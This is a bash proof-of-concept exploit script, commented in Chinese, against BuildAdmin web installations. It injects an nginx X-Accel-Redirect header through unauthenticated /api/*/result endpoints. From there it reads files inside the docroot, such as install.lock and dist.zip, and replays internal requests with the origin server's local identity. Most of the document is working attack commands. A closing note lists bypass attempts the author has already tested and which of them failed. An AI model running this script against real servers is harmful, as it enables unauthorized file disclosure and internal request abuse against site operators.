#!/usr/bin/env bash
# BuildAdmin /api/*/result 免登录 header[] 注入 → nginx X-Accel-Redirect 内部重定向
#   能力：docroot 内任意文件读取 + 以源站本地身份内部重放本 vhost 任意 URI
# 用法: T=http://<BA_IP> ./buildadmin_x_accel_redirect_read.sh
# 前置: 直连源站 :80；本机有代理必须 --noproxy '*'；curl 用 -g 保持 header[...] 原样
set -u
T="${T:?set T=http://<buildadmin_origin_ip>}"
EP="${EP:-/index.php/api/common/result}"     # 可换 coin_data / install / task
CURL="curl -g -sS --noproxy '*' --max-time 20"

xar() {  # $1 = 内部重定向目标 URI（不带 query）
  $CURL -D - "$T$EP?msg=zz&header[X-Accel-Redirect]=$1"
}

echo "== Step0 基线：免鉴权 + msg 绑定 =="
$CURL -D - "$T$EP?msg=zz"; echo

echo
echo "== Step1 定性：X-Accel-Redirect=/index.html =="
echo "   成立 => 200 + 大体积 + ETag/Last-Modified；未消费 => 200/51B 且头原样回显"
xar /index.html | head -c 600; echo

echo
echo "== Step2 负控：不存在的内部 URI 应由 nginx 自己回 404/146B =="
$CURL -D - -o /dev/null -w '\n[http_code=%{http_code} size=%{size_download}]\n' \
  "$T$EP?msg=zz&header[X-Accel-Redirect]=/zzz_noexist_zz1"

echo
echo "== Step3 读 docroot 内文件 =="
for f in /install.lock /robots.txt /dist.zip /index.html; do
  printf '\n-- %s --\n' "$f"
  $CURL -D /tmp/xar_hdr.txt -o "/tmp/xar_$(echo "$f" | tr '/' '_').bin" "$T$EP?msg=zz&header[X-Accel-Redirect]=$f"
  grep -Ei '^(HTTP/|content-length|content-type|etag|last-modified)' /tmp/xar_hdr.txt
  printf 'local file: /tmp/xar_%s.bin  head: ' "$(echo "$f" | tr '/' '_')"
  head -c 40 "/tmp/xar_$(echo "$f" | tr '/' '_').bin" | tr -d '\0'; echo
  sleep 1
done

echo
echo "== Step4 内部重放：以源站本地身份再请求一个 PHP 接口 =="
xar /index.php/api/index/appInfo; echo

echo
echo "== Step5 面扩展：另三个白名单控制器 =="
for c in coin_data install task; do
  printf '\n-- controller=%s --\n' "$c"
  $CURL -D - -o /dev/null -w '[http_code=%{http_code} size=%{size_download}]\n' \
    "$T/index.php/api/$c/result?msg=zz&header[X-Accel-Redirect]=/index.html"
  sleep 1
done

cat <<'NOTE'
边界（已实测，别重复走）：
  · ../ 被 nginx 先归一化 → 8 种编码变体全 404/146B，docroot 外（config/database.php、.env）读不到
  · /runtime/ 等 deny 目录对内部重定向同样生效 → 403
  · X-Sendfile / X-Lighttpd-Sendfile 未加载 → 200/51B 原样回显，无效
  · 头值含 %0d%0a → 500（PHP header() 拒绝 CRLF，无响应拆分）
  · 走 CF 前置域 → 530/1016；走本机代理 → 代理页；两者都会造成整片假阴性
NOTE
